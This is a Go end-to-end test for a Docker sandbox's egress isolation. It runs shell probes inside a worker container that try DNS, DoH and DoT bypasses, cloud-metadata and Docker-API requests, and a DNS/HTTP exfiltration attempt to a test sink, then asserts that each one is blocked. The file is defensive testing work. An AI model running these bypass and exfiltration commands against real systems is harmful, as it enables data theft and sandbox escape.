package sandbox

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// Delivery G (real E2E proofs). Unlike TestDockerSandboxE2EContainment, which
// stays opt-in because it needs the shipped worker image prebuilt, this test
// runs wherever a Docker daemon is actually reachable — including the
// existing GitHub Actions go job, which needs no workflow change — and skips
// honestly where there is none. Set ARTEX_E2E_REAL=0 to opt out.
//
// What is real here: the egress proxy image is built from the shipped
// Dockerfile.egress-proxy, the containers/networks/policy are created by the
// production DockerBackend, and every assertion is an observed network
// result inside the worker container. The worker image is a minimal test
// image (same pinned Debian base as Dockerfile.worker, only the probe tools
// plus the real artex-exec-wrap built from this repo exactly as
// Dockerfile.worker builds it — the production backend spec runs it as PID 1
// and wraps every exec with it, so a probe image without it cannot start)
// because the network behaviour under test comes from the backend container
// spec and the proxy, not from worker tooling; the shipped worker image's
// remaining contents remain covered by the opt-in containment E2E.

const (
	e2eWorkerImage = "artex-worker:e2e-g2"
	e2eProxyImage  = "artex-egress-proxy:e2e-g"
)

// e2eRequired: ARTEX_E2E_REAL_REQUIRED=1 turns every "runtime absent" skip
// into a hard failure, so CI can never go green on a silently skipped real
// proof. The dedicated CI step (see the workflow patch prepared with this
// change) sets it; local runs without Docker still skip honestly.
func e2eRequired() bool { return os.Getenv("ARTEX_E2E_REAL_REQUIRED") == "1" }

func e2eSkipOrFail(t *testing.T, format string, args ...any) {
	t.Helper()
	if e2eRequired() {
		t.Fatalf("ARTEX_E2E_REAL_REQUIRED=1 but real E2E cannot run: "+format, args...)
	}
	t.Skipf(format, args...)
}

// e2eEvidence records a PASS marker where CI can see it: stdout (captured
// by go test unless -v), the test log, and — when ARTEX_E2E_EVIDENCE_DIR is
// set — a marker file the workflow step greps after the run.
func e2eEvidence(t *testing.T, marker string) {
	t.Helper()
	fmt.Println(marker)
	t.Log(marker)
	if dir := os.Getenv("ARTEX_E2E_EVIDENCE_DIR"); dir != "" {
		if err := os.MkdirAll(dir, 0o755); err == nil {
			_ = os.WriteFile(filepath.Join(dir, marker+".txt"), []byte(marker+"\n"), 0o644)
		}
	}
}

func dockerCLI(t *testing.T) string {
	t.Helper()
	if os.Getenv("ARTEX_E2E_REAL") == "0" {
		e2eSkipOrFail(t, "ARTEX_E2E_REAL=0: real Docker E2E opted out")
	}
	cli, err := exec.LookPath("docker")
	if err != nil {
		e2eSkipOrFail(t, "no docker CLI: real Docker E2E cannot run here")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	if out, err := exec.CommandContext(ctx, cli, "info", "--format", "{{.ServerVersion}}").CombinedOutput(); err != nil {
		e2eSkipOrFail(t, "docker daemon unreachable (%v): %s", err, strings.TrimSpace(string(out)))
	}
	return cli
}

func buildImageIfMissing(t *testing.T, cli, tag string, build func(ctx context.Context) *exec.Cmd) {
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Minute)
	defer cancel()
	if exec.CommandContext(ctx, cli, "image", "inspect", tag).Run() == nil {
		return
	}
	cmd := build(ctx)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("docker build %s: %v\n%s", tag, err, out)
	}
	t.Cleanup(func() {
		_ = exec.Command(cli, "image", "rm", "-f", tag).Run()
	})
}

func TestRealDockerControlledDNSAndEgress(t *testing.T) {
	cli := dockerCLI(t)
	repoRoot, err := filepath.Abs("..")
	if err != nil {
		t.Fatal(err)
	}

	buildImageIfMissing(t, cli, e2eProxyImage, func(ctx context.Context) *exec.Cmd {
		return exec.CommandContext(ctx, cli, "build", "-q",
			"-f", filepath.Join(repoRoot, "Dockerfile.egress-proxy"),
			"-t", e2eProxyImage, repoRoot)
	})
	// Minimal probe worker: same pinned base digest as Dockerfile.worker,
	// plus the real artex-exec-wrap built from this repo the same way
	// Dockerfile.worker builds it (pinned Go builder, static binary at
	// /usr/local/bin/artex-exec-wrap). The production DockerBackend spec
	// starts the worker with `artex-exec-wrap --init` as PID 1 and wraps
	// every exec with it, so the probe image must carry the real binary —
	// the first CI run of this test failed exactly there (OCI create:
	// stat /usr/local/bin/artex-exec-wrap: no such file).
	workerDockerfile := `
FROM --platform=$BUILDPLATFORM golang:1.26.11-bookworm@sha256:ea47ee45f1284d60f9cc09cb2c3bb4f508c256b640bd8bb30342ff13d1adcb52 AS wrap-build
WORKDIR /src
ARG TARGETOS=linux
ARG TARGETARCH
COPY go.mod go.sum ./
COPY cmd/artex-exec-wrap/ ./cmd/artex-exec-wrap/
RUN CGO_ENABLED=0 GOOS=${TARGETOS} GOARCH=${TARGETARCH} go build -trimpath -ldflags="-s -w" -o /out/artex-exec-wrap ./cmd/artex-exec-wrap

FROM debian:bookworm-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e
RUN apt-get update && apt-get install -y --no-install-recommends \
      bash ca-certificates curl dnsutils netcat-openbsd python3 \
    && rm -rf /var/lib/apt/lists/* \
    && groupadd -g 10001 exec && useradd -u 10001 -g 10001 -d /home/exec -m -s /bin/bash exec \
    && mkdir -p /workspace && chown 10001:10001 /workspace
COPY --from=wrap-build /out/artex-exec-wrap /usr/local/bin/artex-exec-wrap
RUN chmod 0755 /usr/local/bin/artex-exec-wrap
USER 10001:10001
WORKDIR /workspace
CMD ["sleep", "infinity"]
`
	buildImageIfMissing(t, cli, e2eWorkerImage, func(ctx context.Context) *exec.Cmd {
		// Build context is the repo root so the wrap stage can COPY the
		// real cmd/artex-exec-wrap sources; Dockerfile comes from stdin.
		cmd := exec.CommandContext(ctx, cli, "build", "-q", "-t", e2eWorkerImage, "-f", "-", repoRoot)
		cmd.Stdin = strings.NewReader(workerDockerfile)
		return cmd
	})

	wsRoot := t.TempDir()
	auditRoot := t.TempDir()
	_ = os.Chmod(wsRoot, 0o755)
	_ = os.Chmod(auditRoot, 0o755)
	backend := NewDockerBackend(DockerConfig{
		SocketPath:        "/var/run/docker.sock",
		WorkerImage:       e2eWorkerImage,
		ProxyImage:        e2eProxyImage,
		WorkspaceRoot:     wsRoot,
		HostWorkspaceRoot: wsRoot,
		AuditRoot:         auditRoot,
		HostAuditRoot:     auditRoot,
		TaskNetPrefix:     "artex-g-task-",
		EgressNet:         "artex-g-egress-net",
	})
	ctx := context.Background()
	if err := backend.Ping(ctx); err != nil {
		e2eSkipOrFail(t, "docker backend ping failed, treating as no usable daemon: %v", err)
	}
	taskID := fmt.Sprintf("g%d", time.Now().Unix()%100000)
	t.Cleanup(func() {
		_ = backend.Delete(context.Background(), taskID)
		backend.removeNetwork(context.Background(), "artex-g-egress-net")
	})
	for _, dir := range []string{filepath.Join(wsRoot, taskID), filepath.Join(auditRoot, taskID)} {
		if err := os.MkdirAll(dir, 0o777); err != nil {
			t.Fatal(err)
		}
		_ = os.Chmod(dir, 0o777)
	}

	// One probe script; every line is an observed result, marker-checked
	// below. Scope: example.com only.
	script := `
probe_dns() { # name, dig args...
  name=$1; shift
  if dig +time=2 +tries=1 "$@" 2>/dev/null | grep -qE 'ANSWER: [1-9]'; then
    echo "$name=LEAK"
  else
    echo "$name=BLOCKED"
  fi
}
echo "RESOLV=$(grep -E '^nameserver' /etc/resolv.conf | tr '\n' ';')"
probe_dns EMBEDDED_A    @127.0.0.11 example.com A
probe_dns EMBEDDED_AAAA @127.0.0.11 example.com AAAA
probe_dns ALT_UDP       @8.8.8.8 example.com A
probe_dns ALT_TCP       +tcp @8.8.8.8 example.com A
probe_dns ALT2_UDP      @1.1.1.1 example.com A
probe_dns EMBEDDED_TCP  +tcp @127.0.0.11 example.com A
probe_dns EMBEDDED_TCP6 +tcp @127.0.0.11 example.com AAAA
probe_dns ALT_V6_UDP    @2606:4700:4700::1111 example.com A
probe_dns ALT_V6_TCP    +tcp @2001:4860:4860::8888 example.com AAAA
if getent hosts example.com >/dev/null 2>&1; then echo "GETENT=LEAK"; else echo "GETENT=BLOCKED"; fi
if python3 -c 'import socket; socket.getaddrinfo("example.com", 80)' >/dev/null 2>&1; then echo "PYDNS=LEAK"; else echo "PYDNS=BLOCKED"; fi
if curl --noproxy '*' -sS -m 3 -o /dev/null 'https://1.1.1.1/dns-query?name=example.com&type=A' -H 'accept: application/dns-json' 2>/dev/null; then echo "DOH_DIRECT=LEAK"; else echo "DOH_DIRECT=BLOCKED"; fi
if nc -z -w 3 8.8.8.8 853 2>/dev/null; then echo "DOT_DIRECT=LEAK"; else echo "DOT_DIRECT=BLOCKED"; fi
if nc -z -w 3 2606:4700:4700::1111 853 2>/dev/null; then echo "DOT_V6=LEAK"; else echo "DOT_V6=BLOCKED"; fi
if curl --noproxy '*' -sS -m 3 -o /dev/null 'https://8.8.8.8/resolve?name=example.com&type=A' 2>/dev/null; then echo "DOH_HTTPS_IP=LEAK"; else echo "DOH_HTTPS_IP=BLOCKED"; fi
if curl --noproxy '*' -sS -m 3 -o /dev/null 'https://cloudflare-dns.com/dns-query?name=example.com&type=A' -H 'accept: application/dns-json' 2>/dev/null; then echo "DOH_HOST=LEAK"; else echo "DOH_HOST=BLOCKED"; fi
if python3 -c 'import socket,ssl; c=ssl.create_default_context(); s=c.wrap_socket(socket.create_connection(("1.1.1.1",853),3),server_hostname="one.one.one.one")' >/dev/null 2>&1; then echo "DOT_TLS=LEAK"; else echo "DOT_TLS=BLOCKED"; fi
if curl --noproxy '*' -sS -m 3 -o /dev/null http://1.1.1.1/ 2>/dev/null; then echo "DIRECT_IP=LEAK"; else echo "DIRECT_IP=BLOCKED"; fi
echo "META=$(curl -sS -m 5 -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/meta-data/ 2>/dev/null || echo ERR)"
echo "OUTSCOPE=$(curl -sS -m 5 -o /dev/null -w '%{http_code}' http://example.org/ 2>/dev/null || echo ERR)"
# --noproxy '' forces this through the egress proxy: production worker env
# sets NO_PROXY=localhost,127.0.0.1 (the worker's own loopback, inside its
# netns), so a plain curl would bypass the proxy and hit the worker itself
# (connection refused, 000ERR — the second CI run of this test). What must
# be proven is the proxy policy refusing a loopback destination with a
# clean, audited 403, like META/OUTSCOPE.
echo "LOOPBACK=$(curl --noproxy '' -sS -m 5 -o /dev/null -w '%{http_code}' http://127.0.0.1:2375/version 2>/dev/null || echo ERR)"
echo "INSCOPE=$(curl -sS -m 10 -o /dev/null -w '%{http_code}' http://example.com/ 2>/dev/null || echo ERR)"
`
	res, err := backend.Exec(ctx, taskID, ExecRequest{
		Argv:         []string{"bash", "-c", script},
		Workdir:      "/workspace",
		TimeoutMS:    120000,
		ScopeDomains: []string{"example.com"},
	})
	if err != nil {
		t.Fatalf("probe exec: %v", err)
	}
	t.Logf("real docker probe:\n%s\nstderr:\n%s", res.Stdout, res.Stderr)
	for _, want := range []string{
		"EMBEDDED_A=BLOCKED", "EMBEDDED_AAAA=BLOCKED",
		"EMBEDDED_TCP=BLOCKED", "EMBEDDED_TCP6=BLOCKED",
		"ALT_UDP=BLOCKED", "ALT_TCP=BLOCKED", "ALT2_UDP=BLOCKED",
		"ALT_V6_UDP=BLOCKED", "ALT_V6_TCP=BLOCKED",
		"GETENT=BLOCKED", "PYDNS=BLOCKED",
		"DOH_DIRECT=BLOCKED", "DOH_HTTPS_IP=BLOCKED", "DOH_HOST=BLOCKED",
		"DOT_DIRECT=BLOCKED", "DOT_V6=BLOCKED", "DOT_TLS=BLOCKED", "DIRECT_IP=BLOCKED",
		"META=403", "OUTSCOPE=403", "LOOPBACK=403",
		"INSCOPE=200",
	} {
		if !strings.Contains(res.Stdout, want) {
			t.Errorf("missing %q in probe output:\n%s", want, res.Stdout)
		}
	}
	// resolv.conf must name ONLY the dead resolver: if Docker's embedded
	// 127.0.0.11 (or any real resolver) is listed, name lookups can leave
	// through it even when every probe above happened to time out.
	if !strings.Contains(res.Stdout, "RESOLV=nameserver 127.0.0.1;") ||
		strings.Contains(res.Stdout, "127.0.0.11") {
		t.Errorf("worker resolv.conf is not the dead resolver only:\n%s", res.Stdout)
	}
	if strings.Contains(res.Stdout, "=LEAK") {
		t.Errorf("DNS/egress leak observed:\n%s", res.Stdout)
	}

	// The proxy audit log is the second witness: the in-scope name was
	// resolved and allowed by the proxy, the metadata address denied.
	audit, err := os.ReadFile(filepath.Join(auditRoot, taskID, "egress.jsonl"))
	if err != nil {
		t.Fatalf("read proxy audit log: %v", err)
	}
	if !strings.Contains(string(audit), "example.com") || !strings.Contains(string(audit), `"decision":"allow"`) {
		t.Errorf("audit log lacks allowed example.com decision:\n%s", audit)
	}
	if !strings.Contains(string(audit), "169.254.169.254") || !strings.Contains(string(audit), `"decision":"deny"`) {
		t.Errorf("audit log lacks denied metadata decision:\n%s", audit)
	}
	// The loopback refusal must be a policy decision on record, not a
	// connection error: an audit line naming 127.0.0.1 with decision deny.
	loopbackDenied := false
	for _, line := range strings.Split(string(audit), "\n") {
		if strings.Contains(line, "127.0.0.1") && strings.Contains(line, `"decision":"deny"`) {
			loopbackDenied = true
		}
	}
	if !loopbackDenied {
		t.Errorf("audit log lacks denied loopback (127.0.0.1) decision:\n%s", audit)
	}
	// IP pinning effectively used: the allowed example.com connection was
	// dialled to the proxy-resolved, pinned address recorded in the audit
	// (resolved_ip), while every direct-IP/DNS path above was blocked —
	// the pinned proxy path is the only one that reached the target.
	pinned := false
	for _, line := range strings.Split(string(audit), "\n") {
		if strings.Contains(line, "example.com") && strings.Contains(line, `"decision":"allow"`) &&
			strings.Contains(line, `"resolved_ip":"`) && !strings.Contains(line, `"resolved_ip":""`) {
			pinned = true
		}
	}
	if !pinned {
		t.Errorf("audit log lacks pinned resolved_ip on allowed example.com:\n%s", audit)
	}
	e2eDockerSinkExfil(t, cli, backend, taskID)
	if !t.Failed() {
		e2eEvidence(t, "ARTEX_E2E_REAL_DOCKER=PASS")
	}
}

// e2eDockerSinkExfil proves DNS exfiltration never reaches a controlled
// authoritative sink: a sink container on the egress network records every
// DNS query (UDP+TCP) and HTTP hit it receives; the worker then tries to
// exfiltrate a unique label straight to the sink (dig @sinkIP, TCP dig,
// direct HTTP). The sink log must contain zero occurrences of the label.
// If worker egress isolation ever regresses to direct routing, the label
// lands in the sink log and this fails with the evidence attached.
func e2eDockerSinkExfil(t *testing.T, cli string, backend *DockerBackend, taskID string) {
	t.Helper()
	sinkDir := t.TempDir()
	_ = os.Chmod(sinkDir, 0o777)
	sinkPy := `
import socket, threading, http.server
def log(kind, data):
    with open("/sink/hits.log", "a") as f:
        f.write(kind + " " + repr(data) + "\n")
def udp():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("0.0.0.0", 53))
    while True:
        data, _ = s.recvfrom(4096)
        log("dns-udp", data)
def tcp(port=53):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port)); s.listen(5)
    while True:
        c, _ = s.accept()
        log("tcp-%d" % port, c.recv(4096)); c.close()
def udp_port(port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("0.0.0.0", port))
    while True:
        data, _ = s.recvfrom(4096)
        log("udp-%d" % port, data)
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        log("http", self.path)
        self.send_response(200); self.end_headers(); self.wfile.write(b"SINK")
    def log_message(self, *a): pass
threading.Thread(target=udp, daemon=True).start()
threading.Thread(target=tcp, daemon=True).start()
# DoH (443) and DoT/DoQ (853) direct-to-sink attempts land here too.
for _p in (443, 853):
    threading.Thread(target=tcp, args=(_p,), daemon=True).start()
threading.Thread(target=udp_port, args=(853,), daemon=True).start()
http.server.HTTPServer(("0.0.0.0", 80), H).serve_forever()
`
	if err := os.WriteFile(filepath.Join(sinkDir, "sink.py"), []byte(sinkPy), 0o644); err != nil {
		t.Fatal(err)
	}
	name := "artex-g-sink-" + taskID
	_ = exec.Command(cli, "rm", "-f", name).Run()
	out, err := exec.Command(cli, "run", "-d", "--name", name,
		"--network", "artex-g-egress-net",
		"-v", sinkDir+":/sink:rw",
		"--user", "0:0", "--entrypoint", "python3",
		e2eWorkerImage, "/sink/sink.py").CombinedOutput()
	if err != nil {
		t.Fatalf("start sink container: %v\n%s", err, out)
	}
	t.Cleanup(func() { _ = exec.Command(cli, "rm", "-f", name).Run() })
	ipOut, err := exec.Command(cli, "inspect", "-f",
		`{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}`, name).Output()
	if err != nil {
		t.Fatalf("inspect sink: %v", err)
	}
	sinkIP := strings.TrimSpace(string(ipOut))
	if sinkIP == "" {
		t.Fatal("sink container has no egress-network IP")
	}
	time.Sleep(500 * time.Millisecond)
	label := fmt.Sprintf("exfil%d", time.Now().UnixNano()%100000000)
	script := fmt.Sprintf(`
dig +time=2 +tries=1 @%[1]s %[2]s.exfil.test A >/dev/null 2>&1; echo "SINK_UDP=done"
dig +tcp +time=2 +tries=1 @%[1]s %[2]s.exfil.test A >/dev/null 2>&1; echo "SINK_TCP=done"
curl --noproxy '*' -sS -m 3 -o /dev/null http://%[1]s/%[2]s 2>/dev/null; echo "SINK_HTTP=done"
python3 -c 'import socket,sys
for port in (443,853):
    try:
        s=socket.create_connection((sys.argv[1],port),3); s.sendall(sys.argv[2].encode()); s.close()
    except Exception: pass
try:
    u=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); u.sendto(sys.argv[2].encode(),(sys.argv[1],853))
except Exception: pass' %[1]s %[2]s; echo "SINK_DOH_DOT_DOQ=done"
curl -sS -m 5 -o /dev/null -w 'SINK_PROXY=%%{http_code}\n' http://%[1]s/%[2]s 2>/dev/null || echo "SINK_PROXY=ERR"
`, sinkIP, label)
	res, err := backend.Exec(context.Background(), taskID, ExecRequest{
		Argv:         []string{"bash", "-c", script},
		Workdir:      "/workspace",
		TimeoutMS:    60000,
		ScopeDomains: []string{"example.com"},
	})
	if err != nil {
		t.Fatalf("sink exfil probe exec: %v", err)
	}
	t.Logf("sink probe (sink=%s label=%s):\n%s", sinkIP, label, res.Stdout)
	if !strings.Contains(res.Stdout, "SINK_PROXY=403") {
		t.Errorf("proxy did not refuse sink IP with 403:\n%s", res.Stdout)
	}
	time.Sleep(500 * time.Millisecond)
	hits, _ := os.ReadFile(filepath.Join(sinkDir, "hits.log"))
	if strings.Contains(string(hits), label) {
		t.Errorf("DNS/HTTP exfiltration REACHED the sink (label %s):\n%s", label, hits)
	}
}
